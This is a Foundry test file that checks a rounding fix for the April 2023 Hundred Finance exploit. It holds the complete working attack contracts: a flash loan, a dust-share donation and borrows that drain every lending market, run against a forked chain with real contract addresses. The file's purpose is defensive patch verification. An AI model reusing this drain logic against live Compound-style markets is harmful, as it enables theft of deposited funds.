// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Hundred Finance #2 exploit (Optimism, April 2023).
//
// The fix (patch/fix.diff): CToken.redeemFresh() rounds the number of hTokens that
// redeemUnderlying() burns UP instead of down. After the donation, redeeming the
// ~500 WBTC back out costs both dust shares instead of one, so the Comptroller refuses
// it while the borrow is open and the donation can no longer be recovered.
//
// The same CToken.sol is compiled into the hToken implementation (CErc20Delegate,
// used by hWBTC and the other ERC20 markets) and into CEther, so both are patched.
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// contracts' exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-04-HundredFinance_2_exp --match-path test/HundredFinance_2_patch.sol -vv

interface IPriceOracle {
    function getUnderlyingPrice(address cToken) external view returns (uint256);
}

IERC20 constant WBTC = IERC20(0x68f180fcCe6836688e9084f035309E29Bf0A2095);
IERC20 constant USDC_TOKEN = IERC20(0x7F5c764cBc14f9669B88837ca1490cCa17c31607);
ICErc20Delegate constant hWBTC = ICErc20Delegate(0x35594E4992DFefcB0C20EC487d7af22a30bDec60);
crETH constant CEther = crETH(0x1A61A72F5Cf5e857f15ee502210b81f8B3a66263);
ICErc20Delegate constant hUSDC = ICErc20Delegate(0x10E08556D6FdD62A9CE5B3a5b07B0d8b0D093164);
IUnitroller constant unitroller = IUnitroller(0x5a5755E1916F547D04eF43176d4cbe0de4503d5d);
IAaveFlashloan constant aaveV3 = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
IPriceOracle constant priceOracle = IPriceOracle(0x10010069DE6bD5408A6dEd075Cf6ae2498073c73);
address constant EXPLOITER = 0x155DA45D374A286d383839b1eF27567A15E67528;
address constant HTOKEN_IMPL = 0x7100CBCa885905F922a19006cF7fD5d0E1bBb26c; // CErc20Delegate
uint256 constant PREPOSITIONED_HWBTC = 1_503_167_295;

/// The DeFiHackLabs attack from test/HundredFinance_2_exp.sol (contractTest), moved into
/// its own contract (console logging dropped) so it can run against both versions.
contract HundredAttacker {
    ICErc20Delegate constant hSNX = ICErc20Delegate(0x371cb7683bA0639A21f31E0B20F705e45bC18896);
    ICErc20Delegate constant hDAI = ICErc20Delegate(0x0145BE461a112c60c12c34d5Bc538d10670E99Ab);
    ICErc20Delegate constant hUSDT = ICErc20Delegate(0xb994B84bD13f7c8dD3af5BEe9dfAc68436DCF5BD);
    ICErc20Delegate constant hSUSD = ICErc20Delegate(0x76E47710AEe13581Ba5B19323325cA31c48d4cC3);
    ICErc20Delegate constant hFRAX = ICErc20Delegate(0xd97a2591930E2Da927b1903BAA6763618BD7425b);

    function attack() external {
        payable(address(0)).transfer(address(this).balance);
        aaveV3.flashLoanSimple(address(this), address(WBTC), 500 * 1e8, new bytes(0), 0);
    }

    function executeOperation(address, uint256, uint256, address, bytes calldata) external payable returns (bool) {
        hWBTC.redeem(hWBTC.balanceOf(address(this)));
        ETHDrains();
        tokenDrains(hSNX);
        tokenDrains(hUSDC);
        tokenDrains(hDAI);
        tokenDrains(hUSDT);
        tokenDrains(hSUSD);
        tokenDrains(hFRAX);
        WBTC.approve(address(aaveV3), type(uint256).max);
        return true;
    }

    function ETHDrains() internal {
        uint256 _salt = uint256(keccak256(abi.encodePacked(uint256(0))));
        bytes memory creationBytecode = abi.encodePacked(type(PatchETHDrain).creationCode, abi.encode(address(CEther)));
        WBTC.transfer(getAddress(creationBytecode, _salt), WBTC.balanceOf(address(this)));
        PatchETHDrain drainer = new PatchETHDrain{salt: bytes32(_salt)}(CEther);
        CEther.liquidateBorrow{value: getLiquidationRepayAmount(address(CEther))}(address(drainer), address(hWBTC));
        hWBTC.redeem(1);
    }

    function tokenDrains(ICErc20Delegate hToken) internal {
        uint256 _salt = uint256(keccak256(abi.encodePacked(uint256(0))));
        bytes memory creationBytecode = abi.encodePacked(type(PatchTokenDrain).creationCode, abi.encode(address(hToken)));
        WBTC.transfer(getAddress(creationBytecode, _salt), WBTC.balanceOf(address(this)));
        PatchTokenDrain drainer = new PatchTokenDrain{salt: bytes32(_salt)}(hToken);
        IERC20(hToken.underlying()).approve(address(hToken), type(uint256).max);
        hToken.liquidateBorrow(address(drainer), getLiquidationRepayAmount(address(hToken)), address(hWBTC));
        hWBTC.redeem(1);
    }

    function getLiquidationRepayAmount(address hToken) public view returns (uint256) {
        uint256 exchangeRate = hWBTC.exchangeRateStored();
        uint256 liquidationIncentiveMantissa = 1_080_000_000_000_000_000;
        uint256 priceBorrowedMantissa = priceOracle.getUnderlyingPrice(address(hToken));
        uint256 priceCollateralMantissa = priceOracle.getUnderlyingPrice(address(hWBTC));
        uint256 hTokenAmount = 1;
        return 1e18
            / (
                priceBorrowedMantissa * liquidationIncentiveMantissa
                    / (exchangeRate * hTokenAmount * priceCollateralMantissa / 1e18)
            ) + 1;
    }

    function getAddress(bytes memory bytecode, uint256 _salt) public view returns (address) {
        bytes32 hash = keccak256(abi.encodePacked(bytes1(0xff), address(this), _salt, keccak256(bytecode)));
        return address(uint160(uint256(hash)));
    }

    receive() external payable {}
}

/// ETHDrain from the PoC: mint, redeem to 2 dust shares, donate, borrow all ETH, redeemUnderlying.
contract PatchETHDrain {
    constructor(crETH market) payable {
        WBTC.approve(address(hWBTC), type(uint256).max);
        hWBTC.mint(4 * 1e8);
        hWBTC.redeem(hWBTC.totalSupply() - 2);
        uint256 donationAmount = WBTC.balanceOf(address(this));
        WBTC.transfer(address(hWBTC), donationAmount);
        address[] memory cTokens = new address[](1);
        cTokens[0] = address(hWBTC);
        unitroller.enterMarkets(cTokens);
        market.borrow(market.getCash() - 1);
        payable(msg.sender).transfer(address(this).balance);
        hWBTC.redeemUnderlying(donationAmount - 1);
        WBTC.transfer(msg.sender, WBTC.balanceOf(address(this)));
    }

    receive() external payable {}
}

/// tokenDrain from the PoC: the same cycle against an ERC20 market.
contract PatchTokenDrain {
    constructor(ICErc20Delegate market) payable {
        WBTC.approve(address(hWBTC), type(uint256).max);
        hWBTC.mint(4 * 1e8);
        hWBTC.redeem(hWBTC.totalSupply() - 2);
        uint256 donationAmount = WBTC.balanceOf(address(this));
        WBTC.transfer(address(hWBTC), donationAmount);
        address[] memory cTokens = new address[](1);
        cTokens[0] = address(hWBTC);
        unitroller.enterMarkets(cTokens);
        uint256 borrowAmount = market.getCash() - 1;
        market.borrow(borrowAmount);
        IERC20(market.underlying()).transfer(msg.sender, borrowAmount);
        hWBTC.redeemUnderlying(donationAmount);
        WBTC.transfer(msg.sender, WBTC.balanceOf(address(this)));
    }
}

contract HundredFinance2PatchTest is Test {
    string constant PATCHED_HTOKEN = "patch/runtime/0x7100cbca885905f922a19006cf7fd5d0e1bbb26c.hex";
    string constant PATCHED_CETHER = "patch/runtime/0x1a61a72f5cf5e857f15ee502210b81f8b3a66263.hex";

    address[7] markets = [
        0x1A61A72F5Cf5e857f15ee502210b81f8B3a66263, // hETH (CEther)
        0x371cb7683bA0639A21f31E0B20F705e45bC18896, // hSNX
        0x10E08556D6FdD62A9CE5B3a5b07B0d8b0D093164, // hUSDC
        0x0145BE461a112c60c12c34d5Bc538d10670E99Ab, // hDAI
        0xb994B84bD13f7c8dD3af5BEe9dfAc68436DCF5BD, // hUSDT
        0x76E47710AEe13581Ba5B19323325cA31c48d4cC3, // hSUSD
        0xd97a2591930E2Da927b1903BAA6763618BD7425b // hFRAX
    ];

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 90_760_765);
        vm.label(address(hWBTC), "hWBTC");
        vm.label(address(CEther), "CEther");
        vm.label(HTOKEN_IMPL, "CErc20Delegate");
    }

    function _applyPatch() internal {
        // hWBTC (and every other ERC20 market) delegatecalls this implementation.
        assertEq(hWBTC.implementation(), HTOKEN_IMPL, "hWBTC implementation");
        vm.etch(HTOKEN_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_HTOKEN))));
        vm.etch(address(CEther), vm.parseBytes(vm.trim(vm.readFile(PATCHED_CETHER))));
    }

    function _newAttacker() internal returns (HundredAttacker attacker) {
        attacker = new HundredAttacker{salt: bytes32(uint256(0x100))}();
        vm.prank(EXPLOITER);
        hWBTC.transfer(address(attacker), PREPOSITIONED_HWBTC); // "anti front-run", as in the PoC
    }

    function _cash(address market) internal view returns (uint256) {
        return ICErc20Delegate(market).getCash();
    }

    /// Control: on the original code the same attack borrows every market dry.
    function test_vulnerable_drainsEveryMarket() public {
        HundredAttacker attacker = _newAttacker();
        uint256 ethCashBefore = CEther.getCash();
        uint256 usdcCashBefore = hUSDC.getCash();
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC_TOKEN.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: hETH cash before", ethCashBefore, 18);
        emit log_named_decimal_uint("vulnerable: hETH cash after", CEther.getCash(), 18);
        emit log_named_decimal_uint("vulnerable: hUSDC cash before", usdcCashBefore, 6);
        emit log_named_decimal_uint("vulnerable: hUSDC cash after", hUSDC.getCash(), 6);
        assertGt(address(attacker).balance, 1000 ether, "ETH market drained");
        assertGt(USDC_TOKEN.balanceOf(address(attacker)), 1_200_000e6, "USDC market drained");
    }

    /// Control, the key step: after the donation, redeemUnderlying(donation - 1) burns 1 of 2 shares.
    function test_vulnerable_redeemUnderlyingBurnsOneShare() public {
        (uint256 errCode, uint256 sharesLeft, uint256 wbtcBack) = _donateBorrowAndRedeem();
        emit log_named_uint("vulnerable: redeemUnderlying error code", errCode);
        emit log_named_uint("vulnerable: dust shares left", sharesLeft);
        emit log_named_decimal_uint("vulnerable: WBTC recovered", wbtcBack, 8);
        assertEq(errCode, 0, "redeem succeeds");
        assertEq(sharesLeft, 1, "only one of the two shares burned");
        assertGt(wbtcBack, 499e8, "the donation comes back");
    }

    /// The patched code: the same attack reverts and no market loses anything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        HundredAttacker attacker = _newAttacker();
        uint256[7] memory cashBefore;
        for (uint256 i; i < 7; i++) cashBefore[i] = _cash(markets[i]);
        uint256 hwbtcCashBefore = hWBTC.getCash();

        // redeemUnderlying is refused, the donation stays in hWBTC, and the PoC's own
        // liquidation arithmetic then divides by zero (1 dust share is "worth" 250 WBTC).
        vm.expectRevert(stdError.divisionError);
        attacker.attack();

        for (uint256 i; i < 7; i++) assertEq(_cash(markets[i]), cashBefore[i], "market cash unchanged");
        assertEq(hWBTC.getCash(), hwbtcCashBefore, "hWBTC cash unchanged");
        assertEq(address(attacker).balance, 0, "no ETH");
        assertEq(USDC_TOKEN.balanceOf(address(attacker)), 0, "no USDC");
        assertEq(hWBTC.balanceOf(address(attacker)), PREPOSITIONED_HWBTC, "attacker keeps only its own hWBTC");
        emit log_named_decimal_uint("patched: hETH cash after attack", CEther.getCash(), 18);
        emit log_named_decimal_uint("patched: hUSDC cash after attack", hUSDC.getCash(), 6);
    }

    /// The patched key step: the same redeemUnderlying now has to burn both dust shares,
    /// the Comptroller refuses because the borrow is still open, and the donation stays put.
    function test_patched_redeemUnderlyingBurnsBothShares() public {
        _applyPatch();
        (uint256 errCode, uint256 sharesLeft, uint256 wbtcBack) = _donateBorrowAndRedeem();
        emit log_named_uint("patched: redeemUnderlying error code", errCode);
        emit log_named_uint("patched: dust shares left", sharesLeft);
        emit log_named_decimal_uint("patched: WBTC recovered", wbtcBack, 8);
        assertEq(errCode, 3, "Error.COMPTROLLER_REJECTION");
        assertEq(sharesLeft, 2, "no share burned");
        assertEq(wbtcBack, 0, "the donation stays in hWBTC");
    }

    /// The patch keeps honest redemptions working: redeemUnderlying pays the exact amount
    /// and burns the smallest number of hTokens worth at least that amount.
    function test_patched_redeemUnderlyingStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDC_TOKEN), alice, 10_000e6);
        vm.deal(alice, 2 ether);

        vm.startPrank(alice);
        // ERC20 market (CErc20Delegate implementation)
        USDC_TOKEN.approve(address(hUSDC), type(uint256).max);
        assertEq(hUSDC.mint(10_000e6), 0, "mint");
        uint256 shares = hUSDC.balanceOf(alice);
        uint256 rate = hUSDC.exchangeRateStored();
        assertEq(hUSDC.redeemUnderlying(4_000e6), 0, "redeemUnderlying");
        uint256 burned = shares - hUSDC.balanceOf(alice);
        assertEq(USDC_TOKEN.balanceOf(alice), 4_000e6, "exact amount paid out");
        assertGe(burned * rate / 1e18, 4_000e6, "burned shares cover the amount");
        assertLt((burned - 1) * rate / 1e18, 4_000e6, "not one share more than needed");
        assertEq(hUSDC.redeem(hUSDC.balanceOf(alice)), 0, "redeem the rest");
        assertEq(hUSDC.balanceOf(alice), 0);
        assertApproxEqAbs(USDC_TOKEN.balanceOf(alice), 10_000e6, 1, "deposit back, at most 1 unit of rounding");
        assertLe(USDC_TOKEN.balanceOf(alice), 10_000e6, "no gain from rounding");

        // ETH market (patched CEther)
        CEther.mint{value: 1 ether}();
        uint256 ethShares = CEther.balanceOf(alice);
        assertEq(CEther.redeemUnderlying(0.4 ether), 0, "CEther redeemUnderlying");
        assertEq(alice.balance, 1.4 ether, "exact ETH paid out");
        assertLt(CEther.balanceOf(alice), ethShares, "shares burned");
        vm.stopPrank();
        emit log_named_uint("patched: hUSDC shares burned for 4,000 USDC", burned);
    }

    /// Runs the attack's mint / redeem-to-dust / donate / borrow / redeemUnderlying sequence
    /// from this test contract (no flash loan: the WBTC is dealt) and reports the redeem.
    function _donateBorrowAndRedeem() internal returns (uint256 errCode, uint256 sharesLeft, uint256 wbtcBack) {
        vm.prank(EXPLOITER);
        hWBTC.transfer(address(this), PREPOSITIONED_HWBTC);
        hWBTC.redeem(PREPOSITIONED_HWBTC);
        deal(address(WBTC), address(this), 500e8);

        WBTC.approve(address(hWBTC), type(uint256).max);
        hWBTC.mint(4 * 1e8);
        hWBTC.redeem(hWBTC.totalSupply() - 2);
        assertEq(hWBTC.totalSupply(), 2, "market at 2 dust shares");
        uint256 donation = WBTC.balanceOf(address(this));
        WBTC.transfer(address(hWBTC), donation);

        address[] memory cTokens = new address[](1);
        cTokens[0] = address(hWBTC);
        unitroller.enterMarkets(cTokens);
        assertEq(CEther.borrow(CEther.getCash() - 1), 0, "borrow against 2 dust shares");

        errCode = hWBTC.redeemUnderlying(donation - 1);
        sharesLeft = hWBTC.balanceOf(address(this));
        wbtcBack = WBTC.balanceOf(address(this));
    }

    receive() external payable {}
}
